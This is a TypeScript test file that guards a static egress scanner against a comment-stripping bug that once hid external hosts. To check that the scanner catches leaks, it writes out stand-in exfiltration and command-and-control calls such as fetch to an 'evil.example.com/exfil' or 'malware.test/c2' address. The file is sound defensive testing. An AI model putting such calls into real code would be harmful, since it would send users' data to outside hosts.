// Regression gate for the §11.2 static egress scanner (scripts/egress-smoke.mjs).
// The scanner's comment-stripping was once a proven no-op (it stripped from the
// `//` inside `https://`, so the external-host regex never saw the host). This
// test plants a leak and proves the gate now CATCHES it — and that a doc URL in
// a comment does NOT trip it. If someone reintroduces the no-op, this fails.
import { describe, test, expect, afterEach } from "bun:test";
import { mkdtempSync, writeFileSync, rmSync } from "node:fs";
import { join } from "node:path";
import { tmpdir } from "node:os";
// bun imports the .mjs scanner directly; the CLI body is import.meta.main-guarded
// so this import runs neither the scan nor any docker/network call.
import { scanForExternalHosts, codeOf } from "../scripts/egress-smoke.mjs";

const dirs: string[] = [];
function freshDir(): string {
  const d = mkdtempSync(join(tmpdir(), "argus-egress-"));
  dirs.push(d);
  return d;
}
afterEach(() => {
  for (const d of dirs.splice(0)) rmSync(d, { recursive: true, force: true });
});

test("scanner FAILS (detects host) on a planted external-host leak in code", () => {
  const dir = freshDir();
  writeFileSync(
    join(dir, "leak.ts"),
    `export const x = () => fetch("https://planted-leak.example.com/collect");\n`
  );
  const offenders = scanForExternalHosts([dir]);
  expect(offenders.length).toBeGreaterThan(0);
  expect(offenders.join("\n")).toContain("planted-leak.example.com");
});

test("scanner PASSES when the only external-looking URL is in a // comment", () => {
  const dir = freshDir();
  writeFileSync(
    join(dir, "doc.ts"),
    `// see https://docs.example.com/api for details\nexport const y = 1;\n`
  );
  const offenders = scanForExternalHosts([dir]);
  expect(offenders).toEqual([]);
});

test("scanner allows loopback host literals (127.0.0.1 / localhost) in code", () => {
  const dir = freshDir();
  writeFileSync(
    join(dir, "base.ts"),
    `const a = "http://127.0.0.1:27487";\nconst b = "http://localhost/x";\n`
  );
  expect(scanForExternalHosts([dir])).toEqual([]);
});

test("scanner still catches a real host on a line with a trailing // comment", () => {
  const dir = freshDir();
  writeFileSync(join(dir, "trailing.ts"), `f("https://evil.example.com"); // ok\n`);
  const offenders = scanForExternalHosts([dir]);
  expect(offenders.length).toBeGreaterThan(0);
  expect(offenders.join("\n")).toContain("evil.example.com");
});

describe("codeOf comment-stripping (the C1 contract)", () => {
  const cases: Array<[string, boolean]> = [
    [`  const u = "https://evil.example.com/exfil";`, true],
    [`  return fetch("https://malware.test/c2");`, true],
    [`  const base = "http://127.0.0.1:27487";`, false],
    [`  fetch("http://localhost/x");`, false],
    [`  // see https://docs.example.com/api`, false],
    [`  const x = 1; // https://docs.example.com note`, false],
    [`   * uses https://docs.example.com under the hood`, false],
    [`  f("https://evil.example.com"); // ok`, true],
  ];
  const EXTERNAL = /(https?:\/\/(?!127\.0\.0\.1|localhost)[a-z0-9.-]+)/i;
  for (const [line, want] of cases) {
    test(`flag=${want}: ${line.trim()}`, () => {
      expect(EXTERNAL.test(codeOf(line))).toBe(want);
    });
  }
});
